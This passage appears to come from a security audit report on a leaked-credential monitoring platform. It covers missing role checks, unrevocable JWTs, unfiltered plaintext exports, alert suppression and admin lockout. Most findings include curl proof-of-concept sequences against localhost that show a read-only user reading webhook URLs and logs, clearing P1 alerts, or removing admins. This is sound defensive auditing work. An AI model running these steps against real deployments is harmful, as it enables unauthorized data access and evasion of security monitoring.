- **Source scan**: IDOR scan and Authorization scan (duplicate entries reconciled)
- **Classification**: Likely Vulnerable
- **Endpoint / File**: `GET /api/v1/settings` — `backend/app/api/routers.py:459-466`; `backend/app/api/schemas.py:139-147`; `backend/app/db/models.py:79-88`
- **Severity rationale**: Medium. The read path is materially less protected than the write path for the same object. The disclosed `webhook_url` is a credential-stuffing / event-injection target and a network-topology disclosure; `company_domains` and `exclusion_patterns` reveal the exact TLP:AMBER monitoring scope an attacker would need to evade. Ranked below the `GET /sources` finding because the object carries no long-lived third-party secret equivalent to the Telegram `api_hash`.
- **Issue**: `get_settings_route` is guarded only by `Depends(get_current_user)` and returns `ScopeSettingsOut`, whose `output_settings: dict[str, Any]` field is serialised verbatim — including `webhook_url`, the admin-configured SIEM/webhook destination (`models.py:79-88` default: `{"redis_streams_enabled", "webhook_enabled", "webhook_url", "event_schema"}`). No role gate and no API-key scope gate are applied, although the corresponding write route correctly requires `require_roles(Role.ADMIN, scope="admin")`.
- **Impact**: A `read_only` user or a leaked narrowly scoped API key learns the internal SIEM ingestion endpoint (which commonly carries bearer tokens, API keys, or signed query parameters in the URL) as well as `company_domains` and `exclusion_patterns`, which reveal the exact monitoring scope an attacker would need to evade.
- **Proof**:
  ```python
  # backend/app/api/routers.py:459-466 — read is authentication-only
  async def get_settings_route(
      _user: User = Depends(get_current_user),
      session: AsyncSession = Depends(get_session),
  ) -> ScopeSettingsOut:
      rule = await SqlAlchemyScopeRepository(session).get_or_create_default()
      await session.commit()
      return ScopeSettingsOut.model_validate(rule)   # output_settings returned raw

  # backend/app/api/routers.py:469-472 — write for the same object is admin + scope gated
  async def patch_settings_route(
      body: ScopeSettingsUpdateRequest,
      user: User = Depends(require_roles(Role.ADMIN, scope="admin")),
  ```
  Full path: route → `get_current_user` (authentication only) → `get_or_create_default()` → `ScopeSettingsOut` with `output_settings` including `webhook_url`.
- **Remediation**: Return a redacted settings projection to non-admin callers (omit `output_settings.webhook_url`, or the whole `output_settings` object) and require `require_roles(Role.ADMIN, scope="admin")` for the unredacted view, so read and write boundaries match. Option (b) — keeping the route open but redacting `output_settings.webhook_url` — preserves current analyst UI behaviour; option (a) is simpler and matches the write-side boundary.
- **Dynamic Test**:
  ```
  # 1. Log in as a read_only user
  TOKEN=$(curl -s -X POST http://localhost:8000/api/v1/auth/login \
    -H 'Content-Type: application/json' \
    -d '{"username":"<READ_ONLY_USER>","password":"<READ_ONLY_PASSWORD>"}' | jq -r .access_token)

  # 2. Read the Admin-only output configuration as that read_only user
  curl -s http://localhost:8000/api/v1/settings -H "Authorization: Bearer $TOKEN" | jq .output_settings
  # EXPECTED (secure): 403 Forbidden, or output_settings with webhook_url redacted
  # OBSERVED (vulnerable): 200 OK with the full webhook_url and event_schema
  ```

---

##### Run stage log excerpts and the SSE log stream are readable by `read_only` principals — Missing Auth

- **Source scan**: Authorization scan (two entries) and the cross-cutting note in SSRF scan — reconciled
- **Classification**: Likely Vulnerable
- **Endpoint / File**: `GET /api/v1/runs/{run_id}/stages` — `backend/app/api/pipeline_routers.py:282-289`; `GET /api/v1/runs/{run_id}/logs` (SSE) — `backend/app/api/pipeline_routers.py:292-310`; `RunStageOut` at `pipeline_routers.py:89-98`
- **Severity rationale**: Medium. `sast/architecture.md` explicitly classifies `run_stages.log_excerpt` and `pipeline_runs.error_summary` as sensitive ("Must be treated as sensitive because collector exceptions and external content may enter logs"). Collector logs for `secretline`, `telegram_channel`, and `web_bs4` runs can contain mirror/download URLs, scratch and session file paths, Telegram channel identifiers, and exception text from `7z`/`rg`/`curl`/`megadl` invocations. Combined with the `GET /sources` config exposure (finding #4), a `read_only` user can reconstruct the full collection infrastructure. This also provides the cross-privilege read-back channel that turns the SSRF findings into observable probes.
- **Issue**: Both routes apply only `Depends(get_current_user)` — no `require_roles`, no API-key scope — so `read_only` users and any API key (any scope) receive `RunStageOut.log_excerpt` for every stage of every run, and the SSE variant reproduces the full unredacted `log_excerpt` set over a long-lived connection (nginx sets `proxy_buffering off` and `proxy_read_timeout 3600s`, `frontend/nginx.conf:14-15`). Anonymous access is correctly rejected — `test_phase2_api.py:311` asserts `401` without a token — but there is no vertical gate between `read_only` and `admin`.
- **Impact**: `sast/architecture.md` explicitly classifies `run_stages.log_excerpt` and `pipeline_runs.error_summary` as sensitive ("Must be treated as sensitive because collector exceptions and external content may enter logs"). Collector logs for `secretline`, `telegram_channel`, and `web_bs4` runs can contain mirror/download URLs, scratch and session file paths, Telegram channel identifiers, and exception text from `7z`/`rg`/`curl`/`megadl` invocations. Combined with the `GET /sources` config exposure (finding #4), a `read_only` user can reconstruct the full collection infrastructure. This also provides the cross-privilege read-back channel that turns the SSRF findings (#6, #8) into observable probes, and it is the read channel that makes an admin's SSRF error oracle visible to any authenticated principal.
- **Proof**:
  ```python
  # backend/app/api/pipeline_routers.py:282-289 — authentication only
  @pipeline_router.get("/runs/{run_id}/stages", response_model=list[RunStageOut])
  async def list_run_stages(
      run_id: UUID,
      _user: User = Depends(get_current_user),   # <-- any authenticated principal
      session: AsyncSession = Depends(get_session),
  ) -> list[RunStageOut]:
      stages = await SqlAlchemyRunRepository(session).list_stages(run_id)
      return [RunStageOut.model_validate(s) for s in stages]   # <-- log_excerpt returned raw
  ```
  ```python
  # backend/app/api/pipeline_routers.py:292-310 — SSE variant, same missing gate
  @pipeline_router.get("/runs/{run_id}/logs")
  async def stream_run_logs(
      run_id: UUID,
      _user: User = Depends(get_current_user),   # <-- any authenticated principal
      session: AsyncSession = Depends(get_session),
  ) -> StreamingResponse:
      run_repo = SqlAlchemyRunRepository(session)
      run = await run_repo.get_run(run_id)
      if run is None:
          raise HTTPException(status_code=status.HTTP_404_NOT_FOUND, detail="Run not found")
      stages = await run_repo.list_stages(run_id)

      async def _gen():
          for st in stages:
              line = f"[{st.stage}] status={st.status} {st.log_excerpt or ''}".strip()
              yield f"data: {line}\n\n"
              await asyncio.sleep(0)

      return StreamingResponse(_gen(), media_type="text/event-stream")
  ```
  `log_excerpt` is populated with raw collector and pipeline output: `"\n".join(col_res.logs)` for the `fetch` stage (`backend/app/pipeline/runner.py:128`) and `f"fetch failed: {exc}"` for the run-level error summary (line 137). `RunStageOut` (`pipeline_routers.py:89-98`) types `log_excerpt` as `str | None` with no truncation or redaction, and there is no `run_id` ownership or role filter.
- **Remediation**: Restrict run-log access to `analyst`/`admin` (e.g. `require_roles(Role.ADMIN, Role.ANALYST, scope="runs:read")`), applying the same guard to both the JSON and SSE variants so they share one boundary; or redact `log_excerpt` for `read_only` callers. Independently, scrub URLs, file paths, and exception detail from stored log excerpts before persistence, since `sast/architecture.md` classifies them as sensitive.
- **Dynamic Test**:
  ```
  # 1. Log in as a read_only user
  TOKEN=$(curl -s -X POST http://localhost:8000/api/v1/auth/login \
    -H 'Content-Type: application/json' \
    -d '{"username":"<READ_ONLY_USER>","password":"<READ_ONLY_PASSWORD>"}' | jq -r .access_token)

  # 2. Enumerate runs, then read every stage's log excerpt
  RUN_ID=$(curl -s "http://localhost:8000/api/v1/runs?limit=1" -H "Authorization: Bearer $TOKEN" | jq -r '.items[0].id')
  curl -s "http://localhost:8000/api/v1/runs/$RUN_ID/stages" -H "Authorization: Bearer $TOKEN" | jq '.[].log_excerpt'
  # EXPECTED (secure): 403 Forbidden, or log_excerpt redacted/omitted for read_only
  # OBSERVED (vulnerable): 200 OK with raw collector log text (URLs, paths, exception detail)

  # 3. SSE variant
  curl -N "http://localhost:8000/api/v1/runs/$RUN_ID/logs" -H "Authorization: Bearer $TOKEN"
  # EXPECTED (secure): 403 Forbidden
  # OBSERVED (vulnerable): 200 text/event-stream with raw collector log lines
  ```
- **Adjacent non-finding**: XSS scan records that the SSE emitter at `pipeline_routers.py:306-307` does not strip newlines from `log_excerpt`, so a `log_excerpt` containing `\n` can inject additional SSE frames. The frontend (`client.ts:134-139`) splits on `\n`, keeps only lines prefixed `data:`, and renders them as text in `<pre>`, so this is a log-integrity/correctness issue, **not** XSS. Recommendation: strip or escape `\r`/`\n` in `log_excerpt` before SSE emission.

---

##### No JWT revocation — 8-hour tokens survive logout and admin password reset — JWT

- **Source scan**: JWT scan
- **Classification**: Vulnerable
- **Endpoint / File**: `backend/app/security/auth.py:48-66`; `backend/app/config.py:14`; `backend/app/api/deps.py:69-78`; `backend/app/api/routers.py:228-269`; `frontend/src/auth/AuthContext.tsx:57-60` — `JwtTokenProvider.create_access_token` / `decode_token`; `PATCH /api/v1/users/{user_id}` (admin password reset)
- **Severity rationale**: Medium. For a platform whose highest-value operations return plaintext leaked credentials, an 8-hour unrevocable window materially extends the impact of any token theft. Ranked below the other Medium findings on confidentiality impact only because it requires a prior token-theft event rather than being directly exploitable.
- **Issue**: Tokens are issued with `exp = now + jwt_expire_minutes` (default **480 minutes / 8 hours**, `config.py:14`). There is no `jti` claim, no server-side denylist, no logout endpoint, and no per-user token-version or `password_changed_at` check. `decode_token` validates only signature and `exp`. Client logout merely deletes the token from `localStorage`. `PATCH /api/v1/users/{user_id}` resets `password_hash` and records `diff["password_reset"] = True` in the audit trail, but nothing invalidates tokens already issued to that user.
- **Partial mitigations that do exist**: `get_current_user` re-reads the user row on every request and rejects `user is None or not user.active` (`deps.py:75-77`), so account deactivation takes effect immediately, and `require_roles` reads `Role(user.role)` from the database (`deps.py:83`), so a role change takes effect immediately. Neither covers the stolen-token-after-password-reset case.
- **Attack scenario**:
  1. An attacker obtains a valid token — via a shared/observed workstation, a browser extension, an XSS payload reading `localStorage` (`frontend/src/api/client.ts:5-15` stores the token under `dwmon_access_token`), a proxy log, or a backup of the browser profile.
  2. The legitimate user notices suspicious activity and an admin resets the password via `PATCH /api/v1/users/{user_id}`.
  3. The attacker's previously issued token continues to authenticate for up to 8 hours, including plaintext reveal and export calls, because nothing ties the token to the password state.
  4. The user "logs out"; the token remains valid server-side because logout is client-only.
- **Impact**: Stolen credentials remain usable for the full token lifetime with no operator-side remediation short of deactivating the account (which also disables the legitimate user). For a platform whose highest-value operations return plaintext leaked credentials, an 8-hour unrevocable window materially extends the impact of any token theft.
- **Proof**:
  ```
  backend/app/config.py:14               jwt_expire_minutes: int = 480
  backend/app/security/auth.py:48-66     create_access_token issues exp only; decode_token validates signature + exp only
  backend/app/security/auth.py:50-56     no jti claim issued
  backend/app/api/deps.py:69-78          get_current_user re-checks user.active but not a token epoch
  backend/app/api/routers.py:228-269     PATCH /users/{id} resets password_hash; no token invalidation
  frontend/src/auth/AuthContext.tsx:57-60  logout deletes the localStorage token only
  ```
- **Remediation**:
  1. Add a `jti` claim and a Redis-backed denylist keyed by `jti` with TTL = remaining token lifetime; check it in `get_current_user`.
  2. Add a `POST /api/v1/auth/logout` endpoint that denylists the presented token's `jti`.
  3. Add a per-user token epoch (e.g. `users.token_version` or `users.password_changed_at`) included in the JWT and compared in `get_current_user`, so password resets and explicit "revoke all sessions" invalidate outstanding tokens.
  4. Shorten `jwt_expire_minutes` (e.g. 30-60 minutes) and introduce a refresh-token flow, or move the token to an `HttpOnly; Secure; SameSite=Strict` cookie to remove the `localStorage` theft surface.
- **Dynamic Test** (not executed — static assessment only):
  ```
  TOKEN=$(curl -s -X POST https://<host>/api/v1/auth/login \
    -H 'Content-Type: application/json' \
    -d '{"username":"analyst","password":"<pw>"}' | jq -r .access_token)

  # Admin resets the password
  curl -X PATCH https://<host>/api/v1/users/<user-id> \
    -H "Authorization: Bearer <admin-token>" -H 'Content-Type: application/json' \
    -d '{"password":"NewStrongPassw0rd!"}'

  # Old token still authenticates -> confirms no revocation
  curl -H "Authorization: Bearer $TOKEN" https://<host>/api/v1/auth/me
  ```

---

##### False-positive and verified-invalid findings are exported as live plaintext credentials — Business Logic

- **Source scan**: Business logic scan
- **Classification**: Vulnerable
- **Endpoint / File**: `backend/app/services/export_service.py:30-49,61-102`; `backend/app/repositories/sqlalchemy.py:146-189`; `backend/app/api/routers.py:527-562` — `GET /api/v1/exports/csv`, `GET /api/v1/exports/xlsx`
- **Severity rationale**: Medium. Confidentiality impact is real but indirect: credentials the security team has already determined are not genuine are delivered in plaintext to downstream IR/IAM consumers, driving unnecessary password resets and false breach notifications. Combined with the missing export audit trail (finding #3), an analyst can suppress findings from the UI's default severity views while they remain fully present in every plaintext export.
- **Business Rule Violated**: Findings an analyst has triaged out of scope (`false_positive`) or confirmed invalid (`verified_invalid`) must not be presented to downstream consumers as live leaked credentials.
- **Issue**: `_load_active_rows` builds `FindingFilter(limit=100_000, offset=0)` with only the default `include_deleted=False`. `FindingFilter` supports a `verification_status` field and `SqlAlchemyFindingRepository.list_findings` applies it, but the export never sets it. Consequently every non-soft-deleted finding is decrypted and emitted, regardless of triage state. `export_xlsx_full` then buckets rows purely by `is_third_party` and `password_status(row["password"])`, so a `false_positive` row with a 12-character plaintext lands in the "Leaked Credentials" sheet with no indication of its triage state — the `validity` column carries the status but is not used for filtering or segregation.
- **Impact**: Downstream consumers (IR playbooks, IAM reset queues, breach-notification workflows) receive credentials the security team has already determined are not real, indistinguishable from genuine leaks except by parsing the `validity` column. This drives unnecessary password resets, false breach notifications, and eroded trust in the export.
- **Proof**:
  ```python
  # backend/app/services/export_service.py:30-49 — no verification_status filter
  async def _load_active_rows(self) -> tuple[list[dict[str, str]], tuple[str, ...]]:
      rule = await self._scope.get_or_create_default()
      company_domains = tuple(rule.company_domains)
      findings, _ = await self._findings.list_findings(FindingFilter(limit=100_000, offset=0))
      out: list[dict[str, str]] = []
      for f in findings:
          pw = self._cipher.decrypt(f.password_encrypted)
          out.append({
              "domain": f.domain, "url": f.source_url or "", "username": f.username,
              "password": pw,                                  # decrypted regardless of triage
              "date": ..., "source": f.source_label,
              "validity": f.verification_status,                # carried, never filtered on
              "notes": f.admin_notes or (f.source_url or ""),
          })
      return out, company_domains
  ```
  ```python
  # backend/app/services/export_service.py:63-66 — bucketing ignores verification_status
  groups: dict[str, list[dict[str, str]]] = {"leaked": [], "partial": [], "none": [], "third_party": []}
  for row in rows:
      key = "third_party" if is_third_party(row["username"], company_domains) else password_status(row["password"]).value
      groups[key].append(row)
  ```
  ```python
  # backend/app/repositories/sqlalchemy.py:160-161 — the filter exists but is unused here
  if flt.verification_status:
      conditions.append(Finding.verification_status == flt.verification_status)
  ```
- **Remediation**: Pass an explicit allow-list to the export filter — e.g. default the plaintext exports to `verification_status not in ("false_positive","verified_invalid")`, or add an `include_statuses` parameter. At minimum, segregate triaged-out rows into a dedicated "Triaged out" sheet in `export_xlsx_full` and add a `verification_status` filter parameter to the export endpoints so callers can scope their own export. Keep the redacted export inclusive but clearly labelled.
- **Dynamic Test**:
  ```
  1. As Analyst, mark a finding with a real plaintext password as false_positive:
       FID=$(curl -sS "http://localhost:8000/api/v1/findings?password_status=leaked&limit=1" \
         -H "Authorization: Bearer $ANALYST_TOKEN" | jq -r '.items[0].id')
       curl -sS -X PATCH http://localhost:8000/api/v1/findings/$FID \
         -H "Authorization: Bearer $ANALYST_TOKEN" -H "Content-Type: application/json" \
         -d '{"verification_status":"false_positive"}' | jq .verification_status
     Expected: "false_positive".
  2. Export the plaintext CSV:
       curl -sS -OJ http://localhost:8000/api/v1/exports/csv -H "Authorization: Bearer $ANALYST_TOKEN"
  3. Search the export for the triaged-out row:
       grep -F "$(curl -sS http://localhost:8000/api/v1/findings/$FID \
         -H "Authorization: Bearer $ANALYST_TOKEN" | jq -r .username)" leaked-credentials.csv
     Expected (vulnerable): the row is present with a real password in the `password` column
     and "false_positive" only in the `validity` column.
  4. Confirm the same row appears in the "Leaked Credentials" sheet of the full XLSX:
       curl -sS -OJ http://localhost:8000/api/v1/exports/xlsx -H "Authorization: Bearer $ANALYST_TOKEN"
       python3 -c "import openpyxl;wb=openpyxl.load_workbook('leaked-credentials.xlsx');\
         print([r for r in wb['Leaked Credentials'].iter_rows(values_only=True) if r[1] and '$USERNAME' in str(r[1])])"
     Expected (vulnerable): the row is present in the leaked sheet.
  5. Confirm the repository filter would have excluded it (proving the gap is in the export):
       curl -sS "http://localhost:8000/api/v1/findings?verification_status=false_positive" \
         -H "Authorization: Bearer $ANALYST_TOKEN" | jq '.total'
     Expected: >= 1 — the API filter works; only the export omits it.
  ```

---

##### Notification read-state is global, writable by any authenticated principal, and unaudited — IDOR / Missing Auth / Business Logic

- **Source scan**: IDOR scan (Vulnerable), Authorization scan (Vulnerable), Business logic scan (Exploitable) — three duplicate entries reconciled
- **Classification**: Vulnerable
- **Endpoint / File**: `PATCH /api/v1/notifications/{notification_id}/read` and `GET /api/v1/notifications` — `backend/app/api/pipeline_routers.py:313-342`; `backend/app/repositories/sqlalchemy.py:313-341`; `backend/app/db/models.py:227-241`; `backend/app/pipeline/runner.py:138-143,308-315`
- **Severity rationale**: Medium. This is a detection-evasion primitive against the platform's primary in-app escalation signal for exposed company credentials, reachable by the lowest-privilege principal and unauditable. Ranked below the settings/log disclosure findings because it suppresses rather than discloses data.
- **Business Rule Violated**: Read-only principals must not mutate application state. Alert acknowledgement must be per-user and attributable, so that one analyst cannot suppress an alert for the whole team.
- **Issue**: `mark_notification_read` depends only on `get_current_user` — no `require_roles`, no scope requirement. Any authenticated principal, including `read_only`, can mark any notification read. The `Notification` model has no `user_id` and no per-user read state; `read` is a single global boolean. `list_notifications` likewise has no ownership filter, so all users see the same global list. There is no audit event for acknowledgement, no bulk-clear, and no way to distinguish who suppressed an alert. It is the **sole** write route in the application without a role gate — every other write route uses `require_roles`: `PATCH /findings/{id}` (line 351), `DELETE /findings/{id}` (line 379), `POST /findings/{id}/restore` (line 403), `PATCH /settings` (line 472), `POST /settings/reclassify` (line 496), `POST /sources` (line 181), `PATCH /sources/{id}` (line 207), `POST /sources/{id}/test` (line 233), `POST /sources/{id}/run` (line 252), `POST /uploads/oathnet-html` (line 349).
- **Impact**: `NotificationService.notify` (`backend/app/services/notification_service.py:16-32`) is the platform's only in-app alerting channel for **P1 candidate findings** and **pipeline fetch failures**. A read-only user (or a leaked, narrowly scoped API key) can enumerate notification IDs via `GET /api/v1/notifications` and mark the entire queue read, hiding P1 credential-exposure alerts and pipeline-failure alerts from the analysts and admins who must act on them, with no audit trail to attribute the suppression. Because there is no ownership model at all, the same call also lets one analyst clear another analyst's unread queue. Combined with the API-key lifecycle gaps (finding #5), a single low-privilege credential can quietly and permanently blind the team's P1 alerting. This also breaks the integrity of the unread badge used in the workbench shell (`frontend/src/components/AppShellLayout.tsx:96`).
- **Proof**:
  ```python
  # backend/app/api/pipeline_routers.py:332-342 — authentication only; no role, no scope, no owner check
  @pipeline_router.patch("/notifications/{notification_id}/read", response_model=NotificationOut)
  async def mark_notification_read(
      notification_id: UUID,
      _user: User = Depends(get_current_user),        # any role incl. read_only
      session: AsyncSession = Depends(get_session),
  ) -> NotificationOut:
      row = await SqlAlchemyNotificationRepository(session).mark_read(notification_id)
      if row is None:
          raise HTTPException(status_code=404, detail="Notification not found")
      await session.commit()                          # no AuditEvent written
      return NotificationOut.model_validate(row)
  ```
  ```python
  # backend/app/repositories/sqlalchemy.py:336-341 — bare primary-key fetch, unconditional mutation
  async def mark_read(self, notification_id: UUID) -> Notification | None:
      row = await self._s.get(Notification, notification_id)
      if row is not None:
          row.read = True
          await self._s.flush()
      return row
  ```
  ```python
  # backend/app/db/models.py:227-241 — no user_id, single global read flag
  class Notification(Base):
      __tablename__ = "notifications"
      id: Mapped[UUID] = ...
      level: Mapped[str] = ...
      title: Mapped[str] = ...
      body: Mapped[str] = ...
      run_id: Mapped[UUID | None] = ...
      finding_id: Mapped[UUID | None] = ...
      read: Mapped[bool] = mapped_column(Boolean, nullable=False, default=False)
      created_at: Mapped[datetime] = ...
  ```
  ```python
  # backend/app/pipeline/runner.py:308-315 — the P1 signal this endpoint can suppress
  if f.severity == Severity.P1_CANDIDATE.value:
      await self._notifications.notify(
          level="critical",
          title=f"New P1 candidate: {f.username}",
          body=f"Exposed plaintext on {f.domain} ({f.source_label})",
          run_id=run.id, finding_id=f.id,
      )
  ```
  Full path: route → `get_current_user` (authentication only) → `mark_read(notification_id)` → `session.get(Notification, id)` → `row.read = True` → commit. No authorization decision on the specific object exists anywhere in the chain.
- **Remediation**:
  1. Introduce per-principal notification state. Add a `notification_reads(notification_id, user_id, read_at)` join table (or a `user_id` column on `notifications` if each alert is intended for one recipient) and scope both the read and the mutation to the caller:
     ```python
     async def mark_read(self, notification_id: UUID, user_id: UUID) -> Notification | None:
         stmt = (
             update(NotificationRead)
             .where(NotificationRead.notification_id == notification_id,
                    NotificationRead.user_id == user_id)
         )
     ```
  2. Gate the mutation with `require_roles(Role.ADMIN, Role.ANALYST, scope="notifications:write")` so read-only principals and narrowly scoped API keys cannot mutate alert state.
  3. Write an `audit_events` row (`actor`, `action="notification.read"`, `target_id`) — the missing audit record is what makes suppression undetectable today.
  4. Scope `list_notifications` to the caller so IDs of other users' alerts are not disclosed.
  5. Consider making critical P1 notifications non-dismissible until the linked finding's `verification_status` changes.
- **Dynamic Test**:
  ```
  1. Generate a real P1-candidate notification (upload a sensitive-host credential):
       printf 'https://identity.example.com:vp@example.com:ValidPass123!\n' > /tmp/p1.txt
       curl -sS -X POST http://localhost:8000/api/v1/uploads/oathnet-html \
         -H "Authorization: Bearer $ANALYST_TOKEN" -F "file=@/tmp/p1.txt" > /dev/null
  2. As Admin, confirm the unread critical alert exists:
       NID=$(curl -sS "http://localhost:8000/api/v1/notifications?unread_only=true" \
         -H "Authorization: Bearer $ADMIN_TOKEN" \
         | jq -r '.items[] | select(.level=="critical") | .id' | head -1)
  3. As a READ-ONLY user, mark it read:
       curl -sS -X PATCH "http://localhost:8000/api/v1/notifications/$NID/read" \
         -H "Authorization: Bearer $READONLY_TOKEN" -i | head -1
     Expected (vulnerable): HTTP 200 — a read-only principal mutated state.
  4. Confirm the alert is now suppressed for the Admin too (global state):
       curl -sS "http://localhost:8000/api/v1/notifications?unread_only=true" \
         -H "Authorization: Bearer $ADMIN_TOKEN" \
         | jq '[.items[] | select(.id=="'"$NID"'")] | length'
     Expected (vulnerable): 0 — the P1 alert is gone from every analyst's unread view.
  5. Confirm there is no audit record of the suppression:
       curl -sS http://localhost:8000/api/v1/audit -H "Authorization: Bearer $ADMIN_TOKEN" \
         | jq '[.items[] | select(.action | test("notification"; "i"))] | length'
     Expected (vulnerable): 0.
  6. Confirm the read flag is a single global boolean with no user dimension:
       docker compose exec postgres psql -U dwmon -d dwmon -c "\d notifications"
     Expected (vulnerable): no user_id column and no notification_reads table.
  7. Control: verify the same read-only token cannot perform a genuinely gated mutation:
       curl -sS -X PATCH "http://localhost:8000/api/v1/findings/$FID" \
         -H "Authorization: Bearer $READONLY_TOKEN" -H "Content-Type: application/json" \
         -d '{"severity":"p3"}' -i | head -1
     Expected: HTTP 403 — proving the role boundary exists elsewhere but not here.
  ```
- **Related manual-review item (excluded from the body)**: IDOR scan records that `GET /api/v1/notifications` returns per-principal alert state (`read`) with no owner column and discloses `title`/`body` values that embed credential metadata (`runner.py:309-315`) and raw collector exception text (`runner.py:138-143`). Whether global notification visibility is an accepted product decision cannot be determined statically; confirm with the owner.

---

##### No last-admin protection and no non-empty scope validation — Business Logic

- **Source scan**: Business logic scan
- **Classification**: Vulnerable
- **Endpoint / File**: `backend/app/api/routers.py:199-269`; `backend/app/services/reclassify_service.py:44-100`; `backend/app/services/auth_service.py:24-50`; `backend/app/domain/classifiers.py:42-47,139-155`; `frontend/src/pages/SettingsPage.tsx:92-93` — `PATCH /api/v1/users/{user_id}`, `PATCH /api/v1/settings`
- **Severity rationale**: Medium. The empty-scope case is the more dangerous of the two: after clearing `company_domains`, the platform continues to collect and store credentials and continues to display findings, but **no finding can ever be classified above `p3`**, no `p1_candidate` notification is ever generated, and no `p1_candidate` SIEM event is ever published — a silent, total failure of the platform's core detection function achievable through the ordinary Settings UI.
- **Business Rule Violated**: At least one active administrator must always remain, and the monitored scope must be non-empty. A security-monitoring platform must not be able to lock out all administrators or silently disable all company-scope detection through ordinary configuration changes.
- **Issue**:
  1. **No last-admin protection.** `update_user_route` blocks an admin from deactivating or demoting *themselves* (`target.id == admin.id`), but nothing counts remaining active admins. Two admins can each demote or deactivate the other, or a single admin can deactivate every other admin and then be deactivated via a second admin-scoped API key, leaving zero administrators. There is no in-band recovery path — only `dwmon create-admin` on the host, which requires container and database access.
  2. **Empty scope is accepted.** `ScopeSettingsUpdateRequest.company_domains` and `exclusion_patterns` are `list[str] | None` with no minimum length. `update_settings` normalises `company_domains` to `sorted({d.strip().lower() for d in company_domains if d.strip()})`, which for an empty or whitespace-only input yields `[]`, and stores it. With `company_domains == []`, `is_company_host` always returns `False`, `classify_identity` returns `EXTERNAL_SITE` for every observation, and `classify_severity` returns at most `p3`. There is no confirmation prompt, no warning, and no validation error. The Settings UI's `handleSave` splits the textarea on newlines and filters empties, so clearing the box and clicking Save sends `[]`.
  3. **Exclusion patterns can be emptied** with the same effect in reverse: `is_excluded_match` returns `False` for everything, so all false-positive suppression stops.
- **Impact**: A single compromised or careless admin action can either lock the platform out of all administrative functions or silently disable all company-scope severity classification. The Overview dashboard's severity breakdown will show a plausible-looking distribution with no P1s, and nothing indicates that the scope is empty.
- **Proof**:
  ```python
  # backend/app/api/routers.py:240-248 — only self-protection, no last-admin count
  if target.id == admin.id:
      if body.active is False:
          raise HTTPException(status_code=400, detail="Cannot deactivate your own account")
      if body.role is not None and body.role != Role.ADMIN:
          raise HTTPException(status_code=400, detail="Cannot demote your own account")
  # no query for COUNT(*) WHERE role='admin' AND active=true
  ```
  ```python
  # backend/app/api/routers.py:249-268 — any other admin can be demoted/deactivated
  diff: dict[str, str | bool] = {}
  if body.role is not None and body.role.value != target.role:
      diff["role"] = body.role.value
  if body.active is not None and body.active != target.active:
      diff["active"] = body.active
  ...
  updated = await auth_svc.update_user(target, role=body.role, active=body.active, password=body.password)
  ```
  ```python
  # backend/app/services/reclassify_service.py:56-64 — empty lists accepted and stored
  if company_domains is not None:
      normalized = sorted({d.strip().lower() for d in company_domains if d.strip()})
      if normalized != sorted(rule.company_domains):
          diff["company_domains"] = {"from": rule.company_domains, "to": normalized}
          rule.company_domains = normalized        # [] is a valid stored value
  if exclusion_patterns is not None and exclusion_patterns != rule.exclusion_patterns:
      diff["exclusion_patterns"] = {"from": rule.exclusion_patterns, "to": exclusion_patterns}
      rule.exclusion_patterns = exclusion_patterns  # [] is a valid stored value
  ```
  ```python
  # backend/app/domain/classifiers.py:42-47, 139-155 — empty scope collapses classification
  def is_company_host(host, company_domains) -> bool:
      clean = host.strip().lower().strip(".")
      if not clean:
          return False
      return any(clean == dom or clean.endswith(f".{dom}") for dom in (d.lower() for d in company_domains))
      # any([]) is False -> no host is ever a company host

  def classify_identity(domain, username, company_domains) -> IdentityClass:
      domains_set = {d.lower() for d in company_domains}      # empty set
      edom = email_domain(username)
      if edom and edom in domains_set:                        # never true
          return IdentityClass.COMPANY_EMAIL
      ...
      return IdentityClass.EXTERNAL_SITE                      # everything lands here
  ```
  ```tsx
  // frontend/src/pages/SettingsPage.tsx:92-93 — clearing the textarea sends []
  company_domains: domainsText.split("\n").map((s) => s.trim()).filter(Boolean),
  exclusion_patterns: exclusionsText.split("\n").map((s) => s.trim()).filter(Boolean),
  ```
- **Remediation**: In `update_user_route`, before applying a demotion or deactivation, count active admins (`SELECT COUNT(*) FROM users WHERE role='admin' AND active=true AND id != :target_id`) and reject with 409 if the result is zero; apply the same check when demoting to a non-admin role. In `update_settings`, reject `company_domains` that normalises to an empty list with a 422, and require an explicit `confirm_scope_change: true` flag (or a two-step confirmation) for any scope reduction. Add a UI warning when the domains textarea is empty and disable Save. Consider alerting (notification + audit event with a distinct action) whenever the scope is reduced, since a scope reduction is a security-relevant event.
- **Dynamic Test**:
  ```
  --- Trigger A: last-admin lockout ---
  1. Create a second admin:
       curl -sS -X POST http://localhost:8000/api/v1/users \
         -H "Authorization: Bearer $ADMIN_TOKEN" -H "Content-Type: application/json" \
         -d '{"username":"admin2","password":"Admin2Password!","role":"admin"}' | jq -r .id
  2. As admin2, deactivate the original admin:
       A2=$(curl -sS -X POST http://localhost:8000/api/v1/auth/login \
         -H "Content-Type: application/json" \
         -d '{"username":"admin2","password":"Admin2Password!"}' | jq -r .access_token)
       curl -sS -X PATCH http://localhost:8000/api/v1/users/$ADMIN1_ID \
         -H "Authorization: Bearer $A2" -H "Content-Type: application/json" \
         -d '{"active":false}' | jq '{username, role, active}'
     Expected (vulnerable): HTTP 200, active=false.
  3. Confirm the self-protection does not fire for admin2 (it targets a different user):
       curl -sS -X PATCH http://localhost:8000/api/v1/users/$ADMIN2_ID \
         -H "Authorization: Bearer $A2" -H "Content-Type: application/json" \
         -d '{"role":"analyst"}' | jq '{username, role, active}'
     Expected (vulnerable): HTTP 200, role=analyst — the last admin demotes themselves
     via a second admin-scoped API key if the self-check blocks the direct call.
  4. Confirm zero active admins remain and no in-band recovery exists:
       docker compose exec postgres psql -U dwmon -d dwmon \
         -c "SELECT count(*) FROM users WHERE role='admin' AND active=true;"
       curl -sS http://localhost:8000/api/v1/users -H "Authorization: Bearer $A2" -i | head -1
     Expected (vulnerable): count = 0 (or 1 with no way to reach it), and every admin route 403s.
  5. Confirm recovery requires host access:
       docker compose exec api dwmon create-admin --username rescue --password 'RescuePass123!'

  --- Trigger B: empty scope silently disables all P1 detection ---
  6. Note the current P1 count:
       curl -sS "http://localhost:8000/api/v1/findings?severity=p1_candidate" \
         -H "Authorization: Bearer $ADMIN_TOKEN" | jq '.total'
  7. Clear the scope (or do it in the UI: empty the "Company domains" textarea, click Save):
       curl -sS -X PATCH http://localhost:8000/api/v1/settings \
         -H "Authorization: Bearer $ADMIN_TOKEN" -H "Content-Type: application/json" \
         -d '{"company_domains":[]}' -i | head -1
